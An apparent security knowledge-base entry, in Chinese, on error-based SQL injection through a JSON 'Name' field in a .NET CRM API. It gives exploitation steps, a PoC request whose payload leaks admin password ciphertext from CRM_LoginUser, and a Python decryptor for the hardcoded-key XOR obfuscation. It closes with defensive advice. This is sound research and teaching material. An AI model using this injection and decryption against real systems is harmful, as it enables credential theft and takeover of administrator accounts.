---
id: web-generic-sqli-json-data-name-where-error-injection-xor-password-decrypt
title: JSON 对象字段拼进 where 条件的报错注入：SQL Server 类型转换错误回显 CRM_LoginUser 口令密文，再用硬编码 -13+XOR 可逆混淆还原管理员明文密码
type: scenario
domain: web
path: web/generic/sqli
technique: json-field-where-error-injection-hardcoded-xor-password-decrypt
tags:
- web
- sqli
- error-based
- json
- dotnet
- sqlserver
- password-decrypt
- xor
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1128
  verified_at: '2026-12-13T07:12:39+08:00'
  notes: 已对照原文与图核对：CommonDict.Edit反序列化data、GetWhere拼接Name、MSSQL报错回显CRM_LoginUser口令密文、AceCRMBestLover异或加13可逆解密；修正key长度15字节
url: /docs/web/generic/sqli/web-generic-sqli-json-data-name-where-error-injection-xor-password-decrypt/
draft: false
kb_aliases:
- CommonDict Edit SQL 注入
- GetWhere Name 拼接
- 报错注入泄 Password
- SQL Server varchar 转 int 报错回显
- 硬编码异或口令解密
- 可逆混淆存储口令
---

## 一句话结论

API 把请求体 JSON 里的 `Name` 字段直接拼进 `where Name='...'` 时，可用 `'+and+1=(select+top+1+Password+from+CRM_LoginUser)--` 让 SQL Server 在“int 与 varchar 子查询结果比较”时抛出类型转换错误，把目标列的值原样回显在错误信息里；若该系统的口令是“逐字符先异或硬编码 key、再 +13、用 + 串接”的可逆混淆，泄露的密文可直接在本地还原成管理员明文密码。

## 原理

- **注入点**：字典编辑接口 `CommonDictController.Edit`（`[HttpPost]`）接收 `enumType` 和 JSON 字符串 `data`，反序列化出对象后用 `ID`、`Name` 构造 `CommonDictFilter` 并调用 `CheckRepeat`。最终进入 `CommonDictService.GetWhere`，它以 `string text = "1=1"` 起步，用 `string.Format("and ID>{0}")` 和字符串拼接 `text + " and Name='" + filter.Name + "'"` 生成 where 条件，`Name` 全程未参数化。
- **为什么用报错而不是回显**：接口本身不返回查询结果，但布尔表达式 `1=(select top 1 Password from CRM_LoginUser)` 会让 SQL Server 尝试把 varchar 口令转成 int 来和 1 比较，失败信息为“在将 varchar 值 '……' 转换成数据类型 int 时失败”，把整段口令密文带进 HTTP 500 响应。
- **闭合方式**：`Name` 取 `'+and+1=(select+top+1+Password+from+CRM_LoginUser)--`，在表单编码中 `+` 还原为空格，SQL 变成 `and Name='' and 1=(select top 1 Password from CRM_LoginUser)--'`，`--` 注释掉尾部引号。
- **口令存储是可逆混淆而非哈希**：程序在保存口令时对每个字符 `c` 做 `ord(c) ^ key[j]` 后加 13，并把得到的整数用 `+` 连接（key 硬编码在程序集里，示例为 15 字节字符串）。因此拿到密文即可反解：按 `+` 分割、每段减 13 取字符，再按 key 循环异或；实现里还有一个细节——异或结果为 0 时落回 key[j] 本身。
- **为什么成立**：注入点位于管理员认证前就可触达的 API（配合 OpenApi 前缀鉴权错位），而口令使用的是对称可逆混淆且密钥硬编码，泄露即等价于明文凭据泄露。

## 触发条件

- 存在把 JSON 字段（如 `Name`）拼接进 SQL where 条件的 API，且无参数化/白名单。
- 后端为 SQL Server（或其它会把类型转换错误原文返回的数据库），且错误信息回显给客户端。
- 目标表（如 `CRM_LoginUser`）中存有可被当前数据库用户读取的口令列。
- 口令采用可逆混淆（硬编码 key 的异或/位移等）而非加盐哈希。

## 利用步骤

1. 找到接收 JSON 字符串参数、内部再拼 where 条件的接口（本例 `POST /api/OpenApi/CommonDict/Edit`，`enumType=69` 走 `CommonDictService.GetWhere`）。
2. 在 `Name` 中闭合单引号并注入布尔子查询：`'+and+1=(select+top+1+Password+from+CRM_LoginUser)--`，观察 HTTP 500 的错误信息。
3. 从“将 varchar 值 '…' 转换成数据类型 int 时失败”中提取口令密文（形如 `61+33+114+127+109+139+131+`）；数据量大时可按 `top 1` 加 `where` 条件逐条枚举其他账号。
4. 按存储算法反解：`+` 分割、每段减 13、按硬编码 key 循环异或（结果为 0 时取 key 字节），得到明文口令。
5. 用还原出的口令登录后台，获得管理员会话，继续利用后台功能（如修改上传白名单）。

## PoC

```http
POST /crm/api/OpenApi/CommonDict/Edit?accesstoken=1&timestamp=1&nonce=1&signature=1 HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

enumType=69&data={"ID":"1","Name":"'+and+1=(select+top+1+Password+from+CRM_LoginUser)--"}
```

响应（500）示例：`在将 varchar 值 '61+33+114+127+109+139+131+' 转换成数据类型 int 时失败。`

```python
def decrypt(enc, key=b"AceCRMBestLover"):
    chars = [chr(int(p) - 13) for p in enc.split('+') if p]
    out = []
    for i, ch in enumerate(chars):
        c = ord(ch) ^ key[i % len(key)]
        out.append(chr(key[i % len(key)] if c == 0 else c))
    return ''.join(out)

# decrypt("61+33+114+127+109+139+131+") -> 测试环境示例明文
```

说明：解密函数按原文算法改写为等价最小实现，key 为原文给出的硬编码示例；未在本机复跑。

## 变体与关联

- 变体：若错误不回显，可改用时间盲注/布尔盲注逐字节取出口令密文；若数据库为 MySQL，可用 `extractvalue/updatexml` 报错或 `and (select ...)` 布尔注入达到同等效果。
- 关联：该注入常与未授权 API 前缀绕过组合，见 [[web-generic-auth-dotnet-openapi-prefix-admin-identity-missing-controller-filter]]；还原出的管理员口令可用于 [[web-generic-file-upload-uploadfileexttype-config-aspx-ashx-webshell]]。
- 关联：其他“硬编码可逆混淆口令”案例可参见源码审计中同类 sink；密钥/算法通常可在程序集字符串或加密工具类中定位。
- 边界：若口令使用加盐哈希、where 参数化、或错误统一返回通用页面，此链需换用盲注并放弃直接解密。

## 检测与防御

- SQL 全部参数化；JSON 反序列化后的对象字段同样不得拼接进 SQL。
- 关闭详细错误回显，统一异常页；数据库账号最小权限，隔离口令表。
- 口令存储使用加盐慢哈希（bcrypt/Argon2），禁止硬编码密钥的对称可逆混淆。
- 审计侧：全局搜索 `string.Format("...'{0}'", ...)`、`" + filter.`、`GetWhere` 一类拼接；排查程序集中的硬编码 key 与自定义加解密工具类。
